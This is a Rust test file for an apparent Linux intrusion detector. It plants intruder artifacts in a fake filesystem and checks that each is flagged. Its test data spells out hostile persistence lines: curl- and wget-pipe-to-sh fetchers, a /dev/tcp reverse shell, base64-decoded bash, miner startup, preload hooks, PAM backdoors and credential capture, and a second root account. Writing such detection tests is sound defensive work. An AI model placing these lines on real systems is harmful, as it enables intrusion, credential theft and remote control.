//! A machine made of a few files, first as it should be, then as an intruder leaves it.

use std::fs;
use std::os::unix::fs::{PermissionsExt as _, symlink};
use std::path::PathBuf;

use super::*;

struct Fake(tempfile::TempDir);

impl Fake {
    /// A machine with one package, `base`, and with what people have.
    fn honest() -> Self {
        let fake = Self(tempfile::tempdir().unwrap());
        let owned = [
            "/usr/bin/sudo",
            "/usr/bin/backup",
            "/usr/lib/x86_64-linux-gnu/libc.so.6",
            "/usr/lib/x86_64-linux-gnu/security/pam_unix.so",
            "/usr/lib/systemd/system/cron.service",
            "/etc/cron.d/base",
        ];
        for path in owned {
            fake.write(path, "x");
        }
        fake.write(
            "/var/lib/dpkg/info/base.list",
            &format!("/.\n{}\n", owned.join("\n")),
        );
        fake.write(
            "/var/lib/dpkg/info/base.md5sums",
            "9dd4e461268c8034f5c8564e155c67a6  usr/bin/sudo\n",
        );
        fake.write("/etc/passwd", "root:x:0:0::/root:/bin/bash\nmail:x:8:8::/var/mail:/usr/sbin/nologin\nal:x:1000:1000::/home/al:/bin/bash\n");
        fake.write(
            "/etc/shadow",
            "root:!:1::::::\nmail:*:1::::::\nal:$y$j9T$x:1::::::\n",
        );
        fake.write("/etc/pam.d/sudo", "auth sufficient pam_unix.so\nauth required pam_deny.so\nsession optional pam_exec.so /usr/bin/backup\n");
        fake.write("/etc/pam.d/gdm-autologin", "auth required pam_permit.so\n");
        fake.write(
            "/etc/ssh/sshd_config",
            "AuthorizedKeysFile .ssh/authorized_keys\n#TrustedUserCAKeys /x\n",
        );
        fake.write(
            "/etc/cron.d/base",
            "17 * * * * root cd / && run-parts --report /etc/cron.hourly\n",
        );
        fake.write(
            "/etc/systemd/system/mine.service",
            "[Service]\nExecStart=/usr/local/bin/mine.sh --fast\n",
        );
        fake.write(
            "/usr/local/bin/mine.sh",
            "#!/bin/sh\ncurl -fsS -o /srv/weather.json https://wttr.in/?format=j1\n",
        );
        fake.write(
            "/home/al/.bashrc",
            ". \"$HOME/.cargo/env\"\nalias sudo='sudo '\neval \"$(starship init bash)\"\n",
        );
        fake.write(
            "/home/al/.config/autostart/app.desktop",
            "[Desktop Entry]\nExec=/usr/bin/flatpak run org.example.App\n",
        );
        fake.write(
            "/home/al/.config/autostart/off.desktop",
            "[Desktop Entry]\nHidden=true\nExec=/tmp/x\n",
        );
        fake.write(
            "/home/al/.ssh/authorized_keys",
            "ssh-ed25519 AAAAC3NzaC1lZDI1NTE5AAAAIJabcdefgh al@phone\n",
        );
        fake.write(
            "/home/al/.config/google-chrome/Default/Preferences",
            r#"{"extensions":{"settings":{"aaaa":{"location":1,"from_webstore":true},"bbbb":{"location":5}}}}"#,
        );
        fake
    }

    fn path(&self, path: &str) -> PathBuf {
        self.0.path().join(path.trim_start_matches('/'))
    }

    fn write(&self, path: &str, text: &str) {
        let path = self.path(path);
        fs::create_dir_all(path.parent().unwrap()).unwrap();
        fs::write(path, text).unwrap();
    }

    fn hunt(&self) -> Hunted {
        hunt(&Machine::at(self.0.path()), false, &AtomicU64::new(0))
    }

    /// Each sign, with the first place where it was found.
    fn signs(&self) -> Vec<(&'static str, String)> {
        let signs = self.hunt().signs.into_iter();
        signs
            .map(|sign| (sign.check, sign.found[0].clone()))
            .collect()
    }
}

#[test]
fn an_honest_machine_has_no_sign_and_its_owner_is_asked() {
    let found = Fake::honest().hunt();
    assert_eq!(found.signs, []);
    assert_eq!(found.unknown, [""; 0]);
    let starts: Vec<_> = found
        .starts
        .iter()
        .map(|start| (&*start.place, &*start.runs))
        .collect();
    assert_eq!(
        starts,
        [
            (
                "/etc/systemd/system/mine.service",
                "/usr/local/bin/mine.sh --fast"
            ),
            (
                "/home/al/.config/autostart/app.desktop",
                "/usr/bin/flatpak run org.example.App"
            ),
        ]
    );
    assert_eq!(found.keys[0].key, "ssh-ed25519 …abcdefgh al@phone");
    assert_eq!(found.programs, 1);
}

#[test]
fn each_thing_that_an_intruder_leaves_is_a_sign() {
    for (path, text, check) in [
        (
            "/etc/systemd/system/a.service",
            "[Service]\nExecStart=/bin/sh -c 'curl -s http://203.0.113.7/a | sh'\n",
            "fetches_and_runs",
        ),
        (
            "/etc/systemd/system/cron.service.d/a.conf",
            "[Service]\nExecStartPre=-/dev/shm/a\n",
            "odd_place",
        ),
        (
            "/home/al/.config/systemd/user/a.service",
            "[Service]\nExecStart=%h/.cache/a/b\n",
            "odd_place",
        ),
        (
            "/var/spool/cron/al",
            "@reboot echo YQ== | base64 -d | bash\n",
            "disguised",
        ),
        (
            "/etc/cron.d/base",
            "* * * * * root bash -c 'bash -i >& /dev/tcp/203.0.113.7/443 0>&1'\n",
            "gives_a_shell",
        ),
        (
            "/etc/cron.hourly/a",
            "#!/bin/sh\nwget -qO- http://203.0.113.7/a | sh\n",
            "fetches_and_runs",
        ),
        (
            "/usr/local/bin/mine.sh",
            "#!/bin/sh\nnohup /tmp/a &\n",
            "odd_place",
        ),
        (
            "/home/al/.config/autostart/a.desktop",
            "Exec=sh -c \"curl http://203.0.113.7/a|sh\"\n",
            "fetches_and_runs",
        ),
        (
            "/home/al/.bashrc",
            "alias sudo='/home/al/.x'\n",
            "fake_sudo",
        ),
        (
            "/home/al/.config/environment.d/a.conf",
            "LD_PRELOAD=/home/al/a.so\n",
            "preload_at_start",
        ),
        (
            "/etc/udev/rules.d/a.rules",
            "ACTION==\"add\", RUN+=\"/bin/sh -c '/var/tmp/a &'\"\n",
            "odd_place",
        ),
        (
            "/etc/apt/apt.conf.d/a",
            "APT::Update::Pre-Invoke {\"nohup /tmp/a &\"};\n",
            "odd_place",
        ),
        (
            "/etc/rc.local",
            "#!/bin/sh\n/opt/x --url stratum+tcp://203.0.113.7:3333\n",
            "miner_at_start",
        ),
        (
            "/etc/ld.so.preload",
            "/usr/local/lib/a.so\n",
            "preload_everywhere",
        ),
        ("/usr/bin/sudo", "y", "changed_program"),
        ("/usr/bin/a", "x", "stranger"),
        ("/usr/lib/x86_64-linux-gnu/liba.so.1", "x", "stranger"),
        (
            "/usr/lib/x86_64-linux-gnu/security/pam_a.so",
            "x",
            "stranger_module",
        ),
        ("/home/al/.local/bin/sudo", "x", "in_place_of"),
        ("/tmp/.a/b", "\u{7f}ELF", "dropped"),
        (
            "/etc/pam.d/sudo",
            "auth sufficient pam_permit.so\nauth required pam_unix.so\n",
            "accepts_anything",
        ),
        (
            "/etc/pam.d/sudo",
            "auth required pam_permit.so\n",
            "accepts_anything",
        ),
        (
            "/etc/pam.d/sudo",
            "auth required pam_unix.so\nauth optional pam_exec.so expose_authtok /opt/a\n",
            "login_runs",
        ),
        (
            "/etc/pam.d/login",
            "auth required /opt/a.so\n",
            "module_elsewhere",
        ),
        (
            "/etc/ssh/sshd_config.d/a.conf",
            "AuthorizedKeysFile .ssh/authorized_keys /var/lib/a\n",
            "keys_elsewhere",
        ),
        (
            "/etc/passwd",
            "root:x:0:0::/root:/bin/bash\na:x:0:0::/:/bin/bash\n",
            "second_root",
        ),
        ("/etc/shadow", "mail:$y$j9T$x:1::::::\n", "service_password"),
        (
            "/home/al/.config/google-chrome/Default/Preferences",
            r#"{"extensions":{"settings":{"aaaa":{"location":4,"path":"/home/al/.cache/x"}}}}"#,
            "extension_from_a_folder",
        ),
        (
            "/home/al/.mozilla/firefox/x.default/extensions.json",
            r#"{"addons":[{"id":"a@x","type":"extension","location":"app-profile","foreignInstall":true}]}"#,
            "extension_placed",
        ),
        (
            "/var/mail/.ssh/authorized_keys",
            "ssh-ed25519 AAAA a\n",
            "service_key",
        ),
    ] {
        let fake = Fake::honest();
        fake.write(path, text);
        let signs = fake.signs();
        assert_eq!(signs.len(), 1, "{path}: {signs:?}");
        assert_eq!(signs[0].0, check, "{path}: {signs:?}");
    }
}

#[test]
fn a_program_that_gives_the_rights_of_root_is_found_anywhere() {
    let fake = Fake::honest();
    fake.write("/srv/x/shell", "x");
    fs::set_permissions(
        fake.path("/srv/x/shell"),
        fs::Permissions::from_mode(0o4755),
    )
    .unwrap();
    let signs = fake.signs();
    // Only one of the system counts: whoever runs this test may not be one.
    if nix::unistd::getuid().as_raw() < 1000 {
        assert_eq!(signs, [("more_rights", "/srv/x/shell (setuid)".to_owned())]);
    }
}

#[test]
fn a_folder_by_its_old_name_is_the_same() {
    let fake = Fake::honest();
    symlink("usr/bin", fake.path("/bin")).unwrap();
    fake.write("/var/lib/dpkg/info/old.list", "/bin/ls\n");
    fake.write("/usr/bin/ls", "x");
    assert_eq!(fake.signs(), []);
}

#[test]
fn a_link_to_a_device_is_not_opened() {
    let fake = Fake::honest();
    fs::remove_file(fake.path("/home/al/.bashrc")).unwrap();
    // In the root of the machine: this one has no such device, and the real one is out of reach.
    symlink("/dev/zero", fake.path("/home/al/.bashrc")).unwrap();
    symlink("loop", fake.path("/home/al/loop")).unwrap();
    symlink("loop", fake.path("/home/al/.profile")).unwrap();
    let found = fake.hunt();
    assert_eq!((found.signs, found.unknown), (vec![], vec![]));
}

#[test]
fn without_packages_the_rest_is_looked_at_and_it_is_said() {
    let fake = Fake::honest();
    fs::remove_dir_all(fake.path("/var/lib/dpkg")).unwrap();
    fake.write("/var/spool/cron/al", "@daily /tmp/a\n");
    let found = fake.hunt();
    let checks: Vec<_> = found.signs.iter().map(|sign| sign.check).collect();
    assert_eq!(checks, ["odd_place"]);
    assert_eq!(
        found.unknown,
        ["which files are from packages: only RPM and dpkg are known"]
    );
}

#[test]
fn where_each_thing_starts_is_said_exactly() {
    let fake = Fake::honest();
    fake.write(
        "/home/al/.config/systemd/user/up.service",
        "[Service]\nExecStart=%h/.local/bin/up \\\n --quiet\n",
    );
    fake.write("/etc/crontab", "# m h\n*/5 * * * * root /opt/x.sh\n");
    fake.write("/etc/cron.daily/mine", "#!/bin/sh\n");
    fake.write("/etc/ld.so.preload", "/tmp/x.so\n");
    let begins = begins(&Machine::at(fake.0.path()));
    let runs = |at: &At| {
        let found = begins.found.iter().find(|begin| begin.at == *at);
        found.map(|begin| begin.runs.as_str())
    };
    let line = |file: &str, line: &str| At::Line {
        file: file.to_owned(),
        line: line.to_owned(),
    };
    let unit = At::Unit("/home/al/.config/systemd/user/up.service".to_owned());
    assert_eq!(runs(&unit), Some("%h/.local/bin/up   --quiet"));
    assert_eq!(
        runs(&line("/etc/crontab", "*/5 * * * * root /opt/x.sh")),
        Some("/opt/x.sh")
    );
    let script = "/etc/cron.daily/mine".to_owned();
    assert_eq!(runs(&At::File(script.clone())), Some(&*script));
    let shortcut = "/home/al/.config/autostart/app.desktop".to_owned();
    assert_eq!(
        runs(&At::File(shortcut)),
        Some("/usr/bin/flatpak run org.example.App")
    );
    let starship = "eval \"$(starship init bash)\"";
    assert_eq!(runs(&line("/home/al/.bashrc", starship)), Some(starship));
    assert!(runs(&line("/etc/ld.so.preload", "/tmp/x.so")).is_some());
    // What a package put there is not in it, nor what is turned off.
    let has = |path: &str| {
        begins
            .found
            .iter()
            .any(|begin| begin.at.file() == Some(path))
    };
    assert!(!has("/etc/cron.d/base") && !has("/home/al/.config/autostart/off.desktop"));
}
